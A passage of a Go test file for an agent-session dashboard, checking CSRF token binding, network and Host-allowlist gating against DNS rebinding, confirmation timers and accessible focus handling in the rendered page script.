		t.Errorf("dashboard renders %d innerHTML occurrences, want %d: the dashboard paints raw git/gh subprocess output, so any new innerHTML needs a deliberate security look (does the assigned string come from a subprocess or any other untrusted source?) before wantInnerHTML is changed", got, wantInnerHTML)
	}
}

// swapContent must build the new subtree OFFLINE (parse into a disconnected
// <template>, then attach it in one shot) on every engine that can, rather than
// rebuild the live #content node in place with `#content.innerHTML = html`.
// The old in-place rebuild of the live node every poll grew renderer memory
// without bound over a long-lived tab (#119). This pins the
// offline-swap mechanism, its <template>-support feature-detect, and guards the
// old live-node default from creeping back. The legacy `content.innerHTML = html`
// branch is a deliberate last resort for engines with no <template> at all (see
// wantInnerHTML) — it uses the `content` variable, not the getElementById literal
// the guard below rejects, so it is intentionally exempt from that guard.
func TestDashboardSwapContentBuildsSubtreeOffline(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	// The old in-place default must be gone: assigning html straight to the LIVE
	// #content node via getElementById is exactly the churn #119 removed.
	if strings.Contains(html, `getElementById('content').innerHTML = html`) {
		t.Error("swapContent still rebuilds the live #content node in place; #119 moved the parse offline")
	}
	// The offline parse, its <template>-support guard, the atomic attach, and the
	// legacy in-place last resort must all be present.
	for _, frag := range []string{
		`var tpl = document.createElement('template');`,
		`if ('content' in tpl) {`,
		`tpl.innerHTML = html;`,
		`content.replaceChildren(tpl.content);`,
		`content.appendChild(tpl.content);`,
		`content.innerHTML = html;`,
	} {
		if !strings.Contains(html, frag) {
			t.Errorf("offline-swap fragment missing from swapContent: %s", frag)
		}
	}
	// Ordering: the ch:contentswap teardown signal must fire BEFORE the new subtree
	// is attached, so subscribers (e.g. unflash) drop their references to the
	// outgoing subtree first.
	iSignal := strings.Index(html, `document.dispatchEvent(new CustomEvent('ch:contentswap'))`)
	iAttach := strings.Index(html, `content.replaceChildren(tpl.content);`)
	if iSignal < 0 || iAttach < 0 {
		t.Fatalf("swapContent landmarks missing: signal=%d attach=%d", iSignal, iAttach)
	}
	if iSignal > iAttach {
		t.Errorf("ch:contentswap must dispatch before the subtree is attached: signal=%d attach=%d", iSignal, iAttach)
	}
}

// The per-row rebase button is part of the opt-in write surface (the agent it
// prompts rewrites and force-pushes a branch), so it must be absent unless
// --enable-merge is on. It types into the agent's pane, so it sits with the other
// session actions and needs a live pane.
func TestDashboardRendersRebaseButtonOnlyWhenEnabled(t *testing.T) {
	base := dashboardData{Agents: []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting, HasPane: true}}}
	off := base // ExecEnabled false
	if strings.Contains(renderDashboard(t, off), `data-action="rebase"`) {
		t.Fatal("rebase button rendered while merge disabled")
	}
	on := base
	on.ExecEnabled = true
	on.CSRFToken = "tok"
	html := renderDashboard(t, on)
	if !strings.Contains(sessionGroup(t, html, "s1"), `data-action="rebase"`) {
		t.Fatal("rebase button missing from the session group while merge enabled")
	}
	paneless := on
	paneless.Agents = []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}}
	if strings.Contains(renderDashboard(t, paneless), `data-action="rebase"`) {
		t.Fatal("rebase button rendered for a row with no pane to type into")
	}
	// Destructive: it must keep the two-step arm/confirm flow.
	if strings.Contains(html, `data-action="rebase" data-noconfirm`) {
		t.Fatal("rebase must not opt out of the confirm step")
	}
}

// An ARMED two-step confirm lives in #content, and window.__ckActionBusy only
// covers a request that is already in flight — not the gap between the arm click
// and the confirm click. A poll landing in that gap must neither discard the
// armed state nor (as it once did) skip the repaint board-wide, freezing every
// OTHER row's status and CI while one reader decides. swapContent therefore
// carries the armed group across the swap by session id and re-arms it, and
// reports whether it painted so the poller only advances the signature when it
// did — recording a signature for a paint that never happened would leave the
// board stale until something else changed it.
func TestDashboardSwapContentCarriesArmedConfirm(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	fn := strings.Index(html, "function swapContent(")
	if fn < 0 {
		t.Fatal("swapContent not found")
	}
	// The board-wide bail-out is gone: an armed row must not stop other rows
	// repainting.
	if strings.Contains(html, "if (document.querySelector('#content .actgroup.confirm')) return;") {
		t.Error("swapContent still skips the whole repaint while a row is armed")
	}
	for _, frag := range []string{
		"if (window.__ckArmSnapshot) armedState = window.__ckArmSnapshot();",
		"armRefocused = !!window.__ckArmRestore(armedState);",
		"window.__ckArmSnapshot = function () {",
		"window.__ckArmRestore = function (list) {",
	} {
		at := strings.Index(html, frag)
		if at < 0 {
			t.Errorf("armed carry-over fragment missing: %s", frag)
		}
	}
	// Both carry-over calls sit inside swapContent, and the restore runs AFTER
	// the innerHTML replacement it is restoring into.
	snap := strings.Index(html, "if (window.__ckArmSnapshot) armedState = window.__ckArmSnapshot();")
	swap := strings.Index(html, "content.replaceChildren(tpl.content);")
	rest := strings.Index(html, "armRefocused = !!window.__ckArmRestore(armedState);")
	if snap < fn || snap >= swap || swap >= rest {
		t.Fatalf("carry-over ordering wrong: swapContent=%d snapshot=%d swap=%d restore=%d", fn, snap, swap, rest)
	}
	// The busy-count guard it complements must still be there, and declining now
	// reports false rather than silently letting the poller advance sig.
	if !strings.Contains(html, "if (window.__ckActionBusy) return false;") {
		t.Error("the in-flight busy guard disappeared (or no longer reports a declined paint)")
	}
	if !strings.Contains(html, "if (swapContent(d.html)) {") {
		t.Error("the poller advances sig without checking that swapContent painted")
	}
}

// The action JS must read the CSRF token that the server actually rendered:
// asserting only the header NAME would pass even if CSRF were bound to nothing.
func TestDashboardBindsCSRFTokenValueIntoActionScript(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	if !strings.Contains(html, `data-csrf="tok"`) {
		t.Fatal("CSRF token not rendered onto <body>")
	}
	if !strings.Contains(html, "var CSRF = document.body.dataset.csrf;") {
		t.Fatal("action script does not initialize CSRF from the rendered token")
	}
	if !strings.Contains(html, "'X-Clodhopper-Token': CSRF,") {
		t.Fatal("the request does not send the bound token in the CSRF header")
	}
}

// A peer that fails remoteAllowed (a LAN host on a --host 0.0.0.0 serve) would
// get a 403 from handleAction for anything that execs, so the dashboard does not
// offer it those buttons — and, since data-csrf rides on the same flag, it gets
// no CSRF token either, so it cannot drive even the exec-free End action by
// hand. The board itself stays fully readable. handleAction remains the real
// gate; this is defence in depth and UX.
func TestDashboardHidesExecActionsForNonAllowedPeer(t *testing.T) {
	base := dashboardData{
		Agents:    []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting, HasPane: true}},
		CSRFToken: "tok",
	}
	gated := base // ExecEnabled false: peer is not on an allowed network
	html := renderDashboard(t, gated)
	for _, a := range []string{"squash", "close", "ready", "rebase", "monitor-ci", "new-monitor", "end"} {
		if strings.Contains(html, `data-action="`+a+`"`) {
			t.Errorf("%s button rendered for a peer that cannot run commands", a)
		}
	}
	if strings.Contains(html, `data-mode="squash"`) {
		t.Error("the PR action radiogroup rendered for a peer that cannot run commands")
	}
	if strings.Contains(html, "data-csrf") {
		t.Error("the CSRF token was handed to a peer that fails the network gate")
	}
	// The read-only board is unaffected.
	if !strings.Contains(html, "feature") {
		t.Error("the roster row itself did not render")
	}

	allowed := base
	allowed.ExecEnabled = true
	html = renderDashboard(t, allowed)
	for _, a := range []string{"squash", "rebase", "monitor-ci", "end"} {
		if !strings.Contains(html, `data-action="`+a+`"`) {
			t.Errorf("%s button missing for an allowed peer", a)
		}
	}
	if !strings.Contains(html, `data-csrf="tok"`) {
		t.Error("the CSRF token is missing for an allowed peer")
	}
}

// buildDashboardData derives ExecEnabled from the REQUEST's peer, not from
// --enable-merge alone: the flag being on is necessary but not sufficient.
func TestBuildDashboardDataExecEnabledFollowsPeer(t *testing.T) {
	db := openTestDB(t)
	cfg := &actionConfig{enabled: true, token: "tok"}
	for _, c := range []struct {
		addr string
		want bool
	}{
		{"127.0.0.1:5555", true},
		{"100.64.0.7:5555", true},
		{"192.168.1.5:5555", false},
	} {
		r := httptest.NewRequest(http.MethodGet, "/", nil)
		r.RemoteAddr = c.addr
		r.Host = "127.0.0.1:4555"
		d, err := buildDashboardData(r, db, newCICache(nil), &peekConfig{cache: newPaneCache()}, cfg)
		if err != nil {
			t.Fatalf("buildDashboardData: %v", err)
		}
		if d.ExecEnabled != c.want {
			t.Errorf("%s: ExecEnabled = %v, want %v", c.addr, d.ExecEnabled, c.want)
		}
	}
}

// An armed confirm on a destructive action must not stay live unattended: it
// disarms itself when the page is hidden and after an idle timeout, both through
// the shared window.__ckDisarm path (never a second hand-rolled teardown) and
// both leaving the same "expired" message behind. The timeout is an INACTIVITY
// timer — interacting with the armed group restarts it — so a reader working
// through a long caveat is never timed out mid-decision.
func TestDashboardArmedConfirmAutoDisarms(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	for _, want := range []string{
		// Hidden page: disarm the whole board, with the same message the timer uses.
		"document.addEventListener('visibilitychange', function () {",
		"if (document.hidden) window.__ckDisarm(document, ARM_EXPIRED_MSG);",
		"var ARM_EXPIRED_MSG = 'confirmation expired — press again';",
		// Idle timer, armed in armConfirm and routed through the shared path.
		"var ARM_IDLE_MS = 60000;",
		"group.__ckArmTimer = setTimeout(function () {",
		"window.__ckDisarm(group, ARM_EXPIRED_MSG);",
		// Interaction inside the armed group restarts the timer (WCAG 2.2.1).
		"function resetArmTimer(ev) {",
		"if (g && g.__ckArmTimer) startArmTimer(g);",
		"document.addEventListener('keydown', resetArmTimer, true);",
		"document.addEventListener('pointerdown', resetArmTimer, true);",
		"document.addEventListener('focusin', resetArmTimer, true);",
		// One teardown path, cancelled from unlock (cancel/re-arm) and fire (confirm).
		"function clearArmTimer(group) {",
	} {
		if !strings.Contains(html, want) {
			t.Errorf("auto-disarm piece missing from the action script: %s", want)
		}
	}
	// unlock() is the shared teardown; the timer must be cancelled there so a
	// cancel or a re-arm cannot leave a stale timer running.
	unlockAt := strings.Index(html, "function unlock(group, clearMsg) {")
	if unlockAt < 0 {
		t.Fatal("unlock not found")
	}
	if !strings.Contains(html[unlockAt:unlockAt+200], "clearArmTimer(group);") {
		t.Error("unlock does not cancel the idle disarm timer")
	}
	// And on confirm: fire() locks the group and owns it from there on.
	fireAt := strings.Index(html, "function fire(group, btn) {")
	if fireAt < 0 {
		t.Fatal("fire not found")
	}
	if !strings.Contains(html[fireAt:fireAt+900], "clearArmTimer(group);") {
		t.Error("fire does not cancel the idle disarm timer on confirm")
	}
	// The row-clearing action list must still exclude rebase (it leaves the row up).
	if !strings.Contains(html, "var clears = (action === 'end' || action === 'dismiss');") {
		t.Error("the row-clearing action list changed (rebase must stay out of it)")
	}
}

// Every disarm path — explicit cancel, idle timeout, hidden tab — removes the
// injected ✕ the reader may be sitting on, which drops keyboard focus to <body>
// with no interaction of the user's own (WCAG 2.4.3). The restore therefore
// lives in unlock, the single teardown path, rather than only on the explicit
// cancel branch.
func TestDashboardDisarmRestoresFocus(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	unlockAt := strings.Index(html, "function unlock(group, clearMsg) {")
	armAt := strings.Index(html, "function armConfirm(group, btn, resumeMs) {")
	if unlockAt < 0 || armAt < unlockAt {
		t.Fatal("unlock/armConfirm not found in the expected order")
	}
	body := html[unlockAt:armAt]
	for _, want := range []string{
		"var hadFocus = document.activeElement && group.contains(document.activeElement)",
		"var armedBtn = group.querySelector('.pract.confirm');",
		"if (hadFocus && (!hadFocus.isConnected || hadFocus.disabled) &&",
		"armedBtn.focus({ preventScroll: true });",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("unlock is missing the focus restore piece: %s", want)
		}
	}
	// The cancel branch must not hand-roll its own restore any more.
	if strings.Contains(html, "if (armedBtn && armedBtn.isConnected && !armedBtn.disabled) armedBtn.focus();") {
		t.Error("the explicit-cancel branch still hand-rolls a focus restore")
	}
}

// With no branch at all the rebase button used to announce "rebase (unknown)
// onto the default branch and force-push". Naming a placeholder is worse than
// naming nothing, so the branch clause is simply omitted.
func TestDashboardRebaseLabelOmitsUnknownBranch(t *testing.T) {
	withBranch := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting, HasPane: true}},
		ExecEnabled: true, CSRFToken: "tok",
	})
	if !strings.Contains(withBranch, `aria-label="rebase feature: ask the agent to run /kitchen-sink:git-rebase"`) {
		t.Error("a known branch is no longer named in the rebase label")
	}
	none := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Status: statusWaiting, HasPane: true}},
		ExecEnabled: true, CSRFToken: "tok",
	})
	if strings.Contains(none, "rebase (unknown)") {
		t.Error("the rebase label still announces a placeholder branch")
	}
	if !strings.Contains(none, `aria-label="rebase: ask the agent to run /kitchen-sink:git-rebase"`) {
		t.Error("the branch clause was not omitted cleanly")
	}
}

// ---------------------------------------------------------------------------
// review round 5
// ---------------------------------------------------------------------------

// /api/pane and /api/action share one gate, which means both configs must be
// handed the same Host-allowlist inputs. Pinning the CONSTRUCTION, not just the
// gate: dropping the wiring fails closed, so nothing would 500 — every
// Tailscale/magicDNS peer would just silently lose peek and every action.
func TestNewServeConfigsWiresTheHostAllowlist(t *testing.T) {
	t.Setenv("CLODHOPPER_ALLOWED_HOSTS", "board.tailnet.ts.net, extra.example")
	// Deliberately asymmetric arguments: panePeek true / enableMerge false so the
	// two booleans cannot be swapped unnoticed, and a paneLines value far outside
	// the accepted range so dropping clampPaneLines cannot pass either.
	peek, act := newServeConfigs("100.64.0.2", true, 999999, false)
	if !peek.enabled {
		t.Error("peekConfig.enabled is not wired from panePeek")
	}
	if act.enabled {
		t.Error("actionConfig.enabled is not wired from enableMerge")
	}
	if peek.lines != clampPaneLines(999999) || peek.lines == 999999 {
		t.Errorf("peekConfig.lines = %d, want the clamped %d", peek.lines, clampPaneLines(999999))
	}

	want := []string{"board.tailnet.ts.net", "extra.example"}
	for _, c := range []struct {
		name     string
		bindHost string
		allowed  []string
	}{
		{"peekConfig", peek.bindHost, peek.allowedHosts},
		{"actionConfig", act.bindHost, act.allowedHosts},
	} {
		if c.bindHost != "100.64.0.2" {
			t.Errorf("%s.bindHost = %q, want the bound host", c.name, c.bindHost)
		}
		if !slices.Equal(c.allowed, want) {
			t.Errorf("%s.allowedHosts = %v, want %v", c.name, c.allowed, want)
		}
	}

	// What that wiring buys, end to end: a magicDNS peer passes the shared gate.
	r := httptest.NewRequest(http.MethodGet, "/api/pane?pane=%253", nil)
	r.RemoteAddr = "100.64.0.9:5555"
	r.Host = "board.tailnet.ts.net"
	if ok, why := execPeerAllowed(r, peek.bindHost, peek.allowedHosts, true); !ok {
		t.Fatalf("a declared magicDNS host was refused for peek: %s", why)
	}
}

// The dashboard RENDER runs the same gate the endpoints run, not bare
// remoteAllowed. A DNS-rebinding page arrives on a loopback socket, so without
// the Host allowlist here the page would be handed data-csrf — and a token, once
// scraped, can be replayed by a peer that sets Host itself. A proxied request is
// unattributable for the same reason and gets a read-only board too.
func TestBuildDashboardDataRenderRunsTheFullGate(t *testing.T) {
	db := openTestDB(t)
	peek := &peekConfig{enabled: true, cache: newPaneCache()}
	cfg := &actionConfig{enabled: true, token: "tok"}
	req := func() *http.Request {
		r := httptest.NewRequest(http.MethodGet, "/", nil)
		r.RemoteAddr = "127.0.0.1:5555"
		r.Host = "127.0.0.1:4555"
		return r
	}

	ok, err := buildDashboardData(req(), db, newCICache(nil), peek, cfg)
	if err != nil {
		t.Fatal(err)
	}
	if !ok.ExecEnabled || !ok.PeekEnabled {
		t.Fatalf("a plain loopback request lost its controls: Exec=%v Peek=%v",
			ok.ExecEnabled, ok.PeekEnabled)
	}

	rebound := req()
	rebound.Host = "evil.example.com"
	proxied := req()
	proxied.Header.Set("X-Forwarded-For", "203.0.113.9")
	for _, c := range []struct {
		name string
		r    *http.Request
	}{
		{"rebound Host", rebound},
		{"proxied request", proxied},
	} {
		got, err := buildDashboardData(c.r, db, newCICache(nil), peek, cfg)
		if err != nil {
			t.Fatal(err)
		}
		if got.ExecEnabled {
			t.Errorf("%s: ExecEnabled = true, want false (it would be handed the CSRF token)", c.name)
		}
		if got.PeekEnabled {
			t.Errorf("%s: PeekEnabled = true, want false", c.name)
		}
		html := renderDashboard(t, got)
		if strings.Contains(html, "data-csrf=") {
			t.Errorf("%s: the CSRF token was emitted into the page", c.name)
		}
	}
}

// A roster row renders two .actgroup elements sharing one data-session (session
// / prform). The armed-confirm carry-over must therefore key on something that
// tells them apart, or a squash arm matches the session group first (DOM order),
// finds no button for its action, and is dropped — every roster row.
func TestDashboardArmRestoreDiscriminatesActionGroups(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents: []Agent{{
			SessionID: "s1", Branch: "feature", Status: statusWaiting,
			TmuxPane: "%12", HasPane: true,
		}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	// The premise: two groups, one session id, distinguished only by class.
	for _, cls := range []string{"actgroup actsession", "actgroup prform"} {
		if !strings.Contains(html, `class="`+cls+`" data-session="s1"`) {
			t.Fatalf("expected a %q group for the session: the discriminator test needs both", cls)
		}
	}
	// A snapshot that cannot name its group kind cannot find its button again;
	// rowform is the merge-queue section's end group.
	for _, frag := range []string{
		"function armGroupKind(g) {",
		"if (g.classList.contains('prform')) return 'prform';",
		"if (g.classList.contains('rowform')) return 'rowform';",
		"if (g.classList.contains('actsession')) return 'actsession';",
		"kind: armGroupKind(g),",
		"if (armGroupKind(g) !== st.kind) continue;",
		// And when the matched group somehow lacks the button, keep scanning
		// instead of abandoning the entry.
		"if (!btn) continue;",
	} {
		if !strings.Contains(html, frag) {
			t.Errorf("arm carry-over lost its group discriminator: %s", frag)
		}
	}
	if strings.Contains(html, "if (!btn) break;") {
		t.Error("__ckArmRestore still abandons the snapshot entry on the first non-matching group")
	}
	// The fail-closed half: an .actgroup carrying none of the three classes must
	// name NO kind, so it can never be matched by a snapshot entry.
	kindAt := strings.Index(html, "function armGroupKind(g) {")
	kindEnd := strings.Index(html[kindAt:], "\n    }")
	if kindAt < 0 || kindEnd < 0 {
		t.Fatal("armGroupKind not found")
	}
	if !strings.Contains(html[kindAt:kindAt+kindEnd], "return '';") {
		t.Error("armGroupKind no longer falls back to the empty (unmatchable) kind")
	}
	if strings.Contains(html, "g.classList.contains('prform') !== st.form") {
		t.Error("__ckArmRestore still discriminates on the prform boolean alone")
	}
}

// The idle disarm is an INACTIVITY timer with a real deadline. __ckArmRestore
// runs on every repaint whose signature changed, so re-arming with a fresh 60s
// would mean an armed destructive confirm never expires on a busy board. It must
// resume what is left instead — and it must drop the pre-swap timeout, or every
// repaint orphans one that later fires on a detached node.
func TestDashboardArmRestoreResumesTheIdleDeadline(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	for _, frag := range []string{
		"function startArmTimer(group, ms) {",
		"var wait = (typeof ms === 'number' && ms > 0) ? ms : ARM_IDLE_MS;",
		"group.__ckArmDeadline = Date.now() + wait;",
		"left: Math.max(0, (g.__ckArmDeadline || 0) - Date.now()),",
		"armConfirm(g, btn, st.left);",
		"function armConfirm(group, btn, resumeMs) {",
		"startArmTimer(group, resumeMs);",
	} {
		if !strings.Contains(html, frag) {
			t.Errorf("the resumable arm deadline is missing a piece: %s", frag)
		}
	}
	// An already-lapsed deadline must EXPIRE, not be rounded up to a fresh minute:
	// `left` clamps at 0, and a backgrounded tab can hand the restore a 0.
	for _, frag := range []string{
		"if (typeof ms === 'number' && ms <= 0) {",
		"window.__ckDisarm(group, ARM_EXPIRED_MSG);",
		"var stillArmed = g.classList.contains('confirm');",
		// stillArmed is a GUARD, not a variable: both consumers must be gated on
		// it, or the restore overwrites the expiry message and — worse —
		// refocuses and re-arms the group armConfirm just tore down.
		"if (stillArmed && st.msg && slot && slot.textContent !== st.msg) slot.textContent = st.msg;",
		"if (stillArmed && st.focused) {",
	} {
		if !strings.Contains(html, frag) {
			t.Errorf("a lapsed deadline is still re-armed for a full ARM_IDLE_MS: %s", frag)
		}
	}
	// ...and it must be declared before the branches that read it.
	declAt := strings.Index(html, "var stillArmed = g.classList.contains('confirm');")
	msgAt := strings.Index(html, "if (stillArmed && st.msg && slot && slot.textContent !== st.msg) slot.textContent = st.msg;")
	focAt := strings.Index(html, "if (stillArmed && st.focused) {")
	if declAt < 0 || msgAt < declAt || focAt < msgAt {
		t.Error("the stillArmed guard is not declared ahead of both branches that consume it")
	}
	// The lapsed branch must RETURN. Without it both pinned lines above survive
	// while execution falls through to `wait = ARM_IDLE_MS`, re-arming the group
	// the disarm just tore down — an expired confirmation granted a fresh minute.
	lapseAt := strings.Index(html, "if (typeof ms === 'number' && ms <= 0) {")
	waitAt := strings.Index(html, "var wait = (typeof ms === 'number' && ms > 0) ? ms : ARM_IDLE_MS;")
	if lapseAt < 0 || waitAt < lapseAt {
		t.Fatal("startArmTimer's lapsed-deadline branch not found ahead of the fresh-wait fallback")
	}
	if !strings.Contains(html[lapseAt:waitAt], "return;") {
		t.Error("the lapsed-deadline branch falls through to a fresh ARM_IDLE_MS instead of returning")
	}

	// The snapshot clears the doomed group's timer before the swap.
	snapAt := strings.Index(html, "window.__ckArmSnapshot = function () {")
	restAt := strings.Index(html, "window.__ckArmRestore = function (list) {")
	if snapAt < 0 || restAt < snapAt {
		t.Fatal("snapshot/restore not found in the expected order")
	}
	snapBody := html[snapAt:restAt]
	clearAt := strings.Index(snapBody, "clearArmTimer(g);")
	if clearAt < 0 {
		t.Fatal("__ckArmSnapshot leaves the pre-swap group's timeout pending, orphaning it")
	}
	// ORDER: the deadline must be READ into the snapshot before clearArmTimer
	// zeroes it. Reversed, `left` is 0 on every snapshot and the restore hands
	// out a fresh full minute each repaint.
	leftAt := strings.Index(snapBody, "left: Math.max(0, (g.__ckArmDeadline || 0) - Date.now()),")
	if leftAt < 0 || leftAt > clearAt {
		t.Error("__ckArmSnapshot clears the arm deadline before recording what is left of it")
	}

	// ORDER: the resumed deadline is re-asserted AFTER the refocus. focus()
	// dispatches focusin synchronously, and the capture-phase resetArmTimer sees
	// the now-armed group and restarts it at a fresh full ARM_IDLE_MS.
	restBody := html[restAt:]
	armAt := strings.Index(restBody, "armConfirm(g, btn, st.left);")
	focusAt := strings.Index(restBody, "if (!tgt.disabled) { tgt.focus({ preventScroll: true }); refocused = true; }")
	reAssertAt := strings.Index(restBody, "startArmTimer(g, st.left);")
	if armAt < 0 || focusAt < 0 || reAssertAt < 0 {
		t.Fatal("__ckArmRestore is missing the arm / refocus / re-assert sequence")
	}
	if armAt >= focusAt || focusAt >= reAssertAt {
		t.Error("__ckArmRestore does not re-assert the resumed deadline after its refocus; " +
			"the synchronous focusin resurrects a full ARM_IDLE_MS")
	}
}

// A keyboard user who armed a destructive confirm has focus on the ✓ confirm
// button. The swap detaches it, and the generic fallback parks focus on
// #content — dumping them out of the group holding a LIVE destructive
// confirmation and making them Tab back through the roster (WCAG 2.4.3). The
// restore therefore re-homes focus itself, and the fallback must stand down.
func TestDashboardArmRestoreKeepsFocusOnTheArmedButton(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	for _, frag := range []string{
		"focused: !!(active && g.contains(active))",
		"var tgt = armFocusTarget(g, st.focusKind) || btn;",
		"if (!tgt.disabled) { tgt.focus({ preventScroll: true }); refocused = true; }",
		"focusKind: armFocusKind(g, active)",
		"return refocused;",
		"if (!armRefocused && active && active !== document.body && !active.isConnected) {",
	} {
		if !strings.Contains(html, frag) {
			t.Errorf("the armed-button focus restore is missing a piece: %s", frag)
		}
	}
	rest := strings.Index(html, "armRefocused = !!window.__ckArmRestore(armedState);")
	fallback := strings.Index(html, "if (!armRefocused && active && active !== document.body && !active.isConnected) {")
	if rest < 0 || fallback < rest {
		t.Fatal("the arm restore must run BEFORE the #content focus fallback")
	}
}

// armFocusKind / armFocusTarget are a MAPPING, not a pair of call sites: the
// kind a control records must resolve back to that same control after the swap.
// A swapped selector or an off-by-one prefix slice silently parks a reader on
// the wrong checkbox (or on nothing), which is precisely the WCAG 2.4.3 failure
// the focus restore exists to prevent — so assert each kind against its
// selector, in both directions.
func TestDashboardArmFocusKindMapsEachControlToItsSelector(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	kindAt := strings.Index(html, "function armFocusKind(g, el) {")
	tgtAt := strings.Index(html, "function armFocusTarget(g, kind) {")
	snapAt := strings.Index(html, "window.__ckArmSnapshot = function () {")
	if kindAt < 0 || tgtAt < kindAt || snapAt < tgtAt {
		t.Fatal("armFocusKind / armFocusTarget not found in the expected order")
	}
	kindBody, tgtBody := html[kindAt:tgtAt], html[tgtAt:snapAt]

	// A focused element OUTSIDE the group must never be attributed to it: the
	// snapshot walks every armed group, so without this the first group would
	// claim whatever the document happens to have focused.
	if !strings.Contains(kindBody, "if (!el || !g.contains(el) || !el.classList) return '';") {
		t.Error("armFocusKind no longer rejects an element outside the group")
	}

	// Each kind string, the class that produces it, and the selector that finds
	// it again. Swapping any two selectors breaks a pair here.
	for _, c := range []struct{ kind, class string }{
		{"cancel", "actcancel"},
		{"admin", "practadmin"},
		{"force", "practforce"},
	} {
		record := "if (el.classList.contains('" + c.class + "')) return '" + c.kind + "';"
		resolve := "if (kind === '" + c.kind + "') return g.querySelector('." + c.class + "');"
		if !strings.Contains(kindBody, record) {
			t.Errorf("armFocusKind does not record %q for .%s: %s", c.kind, c.class, record)
		}
		if !strings.Contains(tgtBody, resolve) {
			t.Errorf("armFocusTarget does not resolve %q back to .%s: %s", c.kind, c.class, resolve)
		}
	}

	// The two attribute-keyed kinds carry a value after a prefix, and the
	// resolver strips exactly that prefix — the offsets are derived from the
	// prefixes here so an off-by-one slice cannot pass.
	for _, c := range []struct{ prefix, class, attr, loopVar string }{
		{"mode:", "prmode", "data-mode", "want"},
		{"act:", "pract", "data-action", "wantAct"},
	} {
		record := "if (el.classList.contains('" + c.class + "')) return '" + c.prefix +
			"' + (el.getAttribute('" + c.attr + "') || '');"
		if !strings.Contains(kindBody, record) {
			t.Errorf("armFocusKind does not record the %q value: %s", c.prefix, record)
		}
		guard := "if (kind && kind.indexOf('" + c.prefix + "') === 0) {"
		gAt := strings.Index(tgtBody, guard)
		if gAt < 0 {
			t.Errorf("armFocusTarget has no %q arm: %s", c.prefix, guard)
			continue
		}
		arm := tgtBody[gAt:]
		if end := strings.Index(arm[1:], "\n      if ("); end > 0 {
			arm = arm[:end]
		}
		slice := "var " + c.loopVar + " = kind.slice(" + strconv.Itoa(len(c.prefix)) + ");"
		if !strings.Contains(arm, slice) {
			t.Errorf("armFocusTarget's %q arm does not strip exactly the prefix: %s", c.prefix, slice)
		}
		match := "getAttribute('" + c.attr + "') === " + c.loopVar
		if !strings.Contains(arm, match) {
			t.Errorf("armFocusTarget's %q arm does not match on %s: %s", c.prefix, c.attr, match)
		}
	}
}

// __ckDisarm leaves an explanatory message behind so the reader is told WHY the
// confirmation went away rather than finding a silently blank row. The branch
// that writes it — not just the constant and its call sites — is what matters.
func TestDashboardDisarmWritesTheExpiryMessage(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	at := strings.Index(html, "window.__ckDisarm = function (root, msg) {")
	if at < 0 {
		t.Fatal("__ckDisarm not found")
	}
	body := html[at:]
	if end := strings.Index(body, "window.__ckArmSnapshot"); end > 0 {
		body = body[:end]
	}
	for _, frag := range []string{
		"if (msg && !groups[i].classList.contains('confirm')) {",
		"var slot = groups[i].querySelector('.actmsg');",
		"if (slot) slot.textContent = msg;",
	} {
		if !strings.Contains(body, frag) {
			t.Errorf("__ckDisarm no longer writes the message into .actmsg: %s", frag)
		}
	}
}

// The "(unknown)" placeholder never reaches a reader: not as an accessible name
// on the end button, and not as the subject of a confirm caveat.
func TestDashboardNoUnknownBranchPlaceholder(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents: []Agent{{
			SessionID: "s1", Status: statusWaiting, TmuxPane: "%12", HasPane: true,
		}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	if strings.Contains(html, "(unknown)") {
		t.Error("a branchless row still renders the \"(unknown)\" placeholder")
	}
	if !strings.Contains(html, `aria-label="end — dismiss this row from the dashboard"`) {
		t.Error("the end button's accessible name still carries a branch placeholder")
	}
	if !strings.Contains(html, "var base = (branch ? branch : 'this worktree') + ': ' + CAVEAT[action];") {
		t.Error("caveatFor still leads with an empty/placeholder branch")
	}
}

// When the roster has no confirmed branch for a row it can still have a GUESS
// (derived from the worktree path). The action groups fall back to it for both
// data-branch — which is what caveatFor reads to name what is about to be
// rewritten — and the rebase/end accessible names. Nothing else renders the
// guess, so without this the whole fallback arm is unexercised.
func TestDashboardActionGroupsFallBackToTheBranchGuess(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents: []Agent{{
			SessionID: "s1", BranchGuess: "guessed", Status: statusWaiting,
